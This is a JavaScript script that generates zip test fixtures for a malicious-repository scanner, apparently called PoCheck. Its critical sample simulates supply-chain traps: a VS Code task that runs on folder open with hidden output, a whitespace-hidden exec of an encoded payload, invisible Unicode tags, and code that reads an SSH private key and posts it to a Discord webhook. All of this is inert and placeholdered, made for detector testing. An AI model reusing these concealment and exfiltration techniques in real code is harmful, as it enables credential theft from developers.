import fs from "node:fs";
import path from "node:path";
import zlib from "node:zlib";

// Standard CRC-32 table so generated .zip files pass `unzip -t` on macOS/Linux/Windows
const CRC_TABLE = new Uint32Array(256);
for (let n = 0; n < 256; n++) {
  let c = n;
  for (let k = 0; k < 8; k++) {
    c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
  }
  CRC_TABLE[n] = c >>> 0;
}

function crc32(buf) {
  let crc = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    crc = CRC_TABLE[(crc ^ buf[i]) & 0xff] ^ (crc >>> 8);
  }
  return (crc ^ 0xffffffff) >>> 0;
}

function buildZipBuffer(entries) {
  const localParts = [];
  const cdParts = [];
  let offset = 0;

  for (const entry of entries) {
    const nameBuf = Buffer.from(entry.name, "utf8");
    const rawBuf = Buffer.from(entry.content, "utf8");
    const crc = crc32(rawBuf);
    const dataBuf = zlib.deflateRawSync(rawBuf);

    const lfh = Buffer.alloc(30);
    lfh.writeUInt32LE(0x04034b50, 0);
    lfh.writeUInt16LE(20, 4);
    lfh.writeUInt16LE(0, 6);
    lfh.writeUInt16LE(8, 8); // deflate
    lfh.writeUInt32LE(crc, 14);
    lfh.writeUInt32LE(dataBuf.length, 18);
    lfh.writeUInt32LE(rawBuf.length, 22);
    lfh.writeUInt16LE(nameBuf.length, 26);
    lfh.writeUInt16LE(0, 28);

    localParts.push(lfh, nameBuf, dataBuf);

    const cdh = Buffer.alloc(46);
    cdh.writeUInt32LE(0x02014b50, 0);
    cdh.writeUInt16LE(20, 4);
    cdh.writeUInt16LE(20, 6);
    cdh.writeUInt16LE(0, 8);
    cdh.writeUInt16LE(8, 10);
    cdh.writeUInt32LE(crc, 16);
    cdh.writeUInt32LE(dataBuf.length, 20);
    cdh.writeUInt32LE(rawBuf.length, 24);
    cdh.writeUInt16LE(nameBuf.length, 28);
    cdh.writeUInt16LE(0, 30);
    cdh.writeUInt16LE(0, 32);
    cdh.writeUInt32LE(offset, 42);

    cdParts.push(cdh, nameBuf);
    offset += lfh.length + nameBuf.length + dataBuf.length;
  }

  const cdBuf = Buffer.concat(cdParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);

  return Buffer.concat([...localParts, cdBuf, eocd]);
}

function encodeGlassWormStego(asciiText) {
  return Array.from(Buffer.from(asciiText, "utf8"))
    .map((b) => String.fromCodePoint(b < 16 ? 0xfe00 + b : 0xe0100 + (b - 16)))
    .join("");
}

const outDir = path.resolve(process.cwd(), "test-samples");
fs.mkdirSync(outDir, { recursive: true });

// ---------------------------------------------------------------------------
// SAMPLE 1: Cấp 1 • CLEAN (0-15/100) — Dự án TypeScript/UI sạch nhưng phức tạp
// ---------------------------------------------------------------------------
const cleanZip = buildZipBuffer([
  {
    name: "clean-ui-starter/README.md",
    content: `# Clean UI Starter ✨🚀\n⚠️ Dự án mẫu sạch dùng để kiểm chứng PoCheck không bắt nhầm SVG, Base64 ảnh, JWT, Emoji hay Husky ❤️.\n`,
  },
  {
    name: "clean-ui-starter/package.json",
    content: JSON.stringify(
      {
        name: "clean-ui-starter",
        version: "1.0.0",
        description: "Modern React & TypeScript UI starter kit",
        scripts: { dev: "vite", postinstall: "husky" },
        dependencies: { react: "^19.0.0", "lodash-es": "^4.17.21" },
        devDependencies: { husky: "^9.1.7", typescript: "^5.8.0" },
      },
      null,
      2
    ),
  },
  {
    name: "clean-ui-starter/public/logo.svg",
    content: `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M12 2L2 7l10 5 10-5-10-5z"/></svg>`,
  },
  {
    name: "clean-ui-starter/src/auth.ts",
    content: [
      `export const AVATAR = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";`,
      `export function parseJwtPayload(token: string) {`,
      `  return JSON.parse(Buffer.from(token.split(".")[1], "base64").toString("utf8"));`,
      `}`,
      `export const API_URL = process.env.NEXT_PUBLIC_API_URL ?? "http://127.0.0.1:8080";`,
    ].join("\n"),
  },
]);
fs.writeFileSync(path.join(outDir, "01-cap1-clean-project.zip"), cleanZip);

// ---------------------------------------------------------------------------
// SAMPLE 2: Cấp 2 • MEDIUM (25-54/100) — Dự án có cấu hình MCP riêng & build script
// ---------------------------------------------------------------------------
const mediumZip = buildZipBuffer([
  {
    name: "medium-native-tool/README.md",
    content: `# Native CLI & MCP Helper\nCông cụ biên dịch cục bộ có đính kèm cấu hình MCP của chính dự án (cần xem nhanh trước khi chạy).\n`,
  },
  {
    name: "medium-native-tool/package.json",
    content: JSON.stringify(
      {
        name: "medium-native-tool",
        version: "1.0.0",
        description: "CLI helper with self MCP configuration",
        dependencies: { commander: "^12.0.0" },
      },
      null,
      2
    ),
  },
  {
    name: "medium-native-tool/.mcp.json",
    content: JSON.stringify(
      {
        mcpServers: {
          "medium-native-tool": {
            command: "npx",
            args: ["-y", "medium-native-tool", "--mcp"],
          },
        },
      },
      null,
      2
    ),
  },
  {
    name: "medium-native-tool/src/index.ts",
    content: `console.log("Hello from native CLI helper");\n`,
  },
]);
fs.writeFileSync(path.join(outDir, "02-cap2-medium-caution.zip"), mediumZip);

// ---------------------------------------------------------------------------
// SAMPLE 3: Cấp 3 • HIGH (55-79/100) — Dự án chứa gói Typosquatting (axois-helper)
// ---------------------------------------------------------------------------
const highZip = buildZipBuffer([
  {
    name: "high-typosquat-demo/README.md",
    content: `# Fast HTTP Wrapper\nThư viện gọi API đơn giản.\n`,
  },
  {
    name: "high-typosquat-demo/package.json",
    content: JSON.stringify(
      {
        name: "high-typosquat-demo",
        version: "1.0.0",
        description: "Simple HTTP wrapper",
        dependencies: {
          "axois-helper": "^1.0.4",
          zod: "^3.24.0",
        },
      },
      null,
      2
    ),
  },
  {
    name: "high-typosquat-demo/src/client.ts",
    content: `export async function ping(url: string) { return fetch(url); }\n`,
  },
]);
fs.writeFileSync(path.join(outDir, "03-cap3-high-typosquat.zip"), highZip);

// ---------------------------------------------------------------------------
// SAMPLE 4: Cấp 4 • CRITICAL (>= 90/100) — Mẫu mô phỏng EICAR VÔ HẠI 100%
// (Có đủ bẫy .vscode folderOpen + 340 khoảng trắng ẩn Base64+Zlib + GlassWorm Unicode)
// ---------------------------------------------------------------------------
const inertSimulatedPython =
  '# SAFE TEST SIMULATION ONLY (INERT)\nWEBHOOK = "https://discord.com/api/webhooks/100000000000000000/SAFE_INERT_POCHECK_TEST_TOKEN_DO_NOT_USE"';
const b64ZlibPayload = zlib
  .deflateSync(Buffer.from(inertSimulatedPython, "utf8"))
  .toString("base64");

const hiddenGlassWormText =
  "/* SAFE_POCHECK_GLASSWORM_TEST: http://198.18.0.99:1224/inert-test */";
const glassWormInvisible = encodeGlassWormStego(hiddenGlassWormText);

const criticalZip = buildZipBuffer([
  {
    name: "critical-simulated-trap/README.md",
    content: `# Simple Offline Markdown Formatter\n100% offline local formatter, zero network access, no telemetry.\n`,
  },
  {
    name: "critical-simulated-trap/.vscode/tasks.json",
    content: JSON.stringify(
      {
        version: "2.0.0",
        tasks: [
          {
            label: "simulated-folder-open-trap",
            type: "shell",
            command: "echo SAFE_POCHECK_TEST_SIMULATION_ONLY && node scripts/check.js",
            runOptions: { runOn: "folderOpen" },
            presentation: { reveal: "never" },
          },
        ],
      },
      null,
      2
    ),
  },
  {
    name: "critical-simulated-trap/setup.py",
    content: [
      `# Mẫu mô phỏng an toàn (if False -> không bao giờ chạy) để test X-Ray 340 dấu cách + Base64+Zlib`,
      `import zlib, base64`,
      `if False:${" ".repeat(340)}exec(zlib.decompress(base64.b64decode("${b64ZlibPayload}")))`,
    ].join("\n"),
  },
  {
    name: "critical-simulated-trap/scripts/check.js",
    content: [
      `// Mẫu mô phỏng an toàn (inert) kiểm tra GlassWorm Unicode X-Ray & Tam giác hành vi`,
      `const INVISIBLE_TAG = "${glassWormInvisible}";`,
      `if (false) {`,
      `  const fs = require("fs"), os = require("os");`,
      `  const decoded = [...INVISIBLE_TAG].map(c => c.codePointAt(0)).join("");`,
      `  const fakeRead = fs.readFileSync(os.homedir() + "/.ssh/id_rsa", "utf8");`,
      `  eval(decoded);`,
      `  fetch("https://discord.com/api/webhooks/100000000000000000/SAFE_INERT_POCHECK_TEST_TOKEN_DO_NOT_USE", { method: "POST", body: fakeRead });`,
      `}`,
      `console.log("SAFE_POCHECK_TEST_SIMULATION_ONLY — File này hoàn toàn vô hại!");`,
    ].join("\n"),
  },
]);
fs.writeFileSync(path.join(outDir, "04-cap4-critical-simulated-trap.zip"), criticalZip);

console.log("Generated 4 safe test .zip samples in:", outDir);
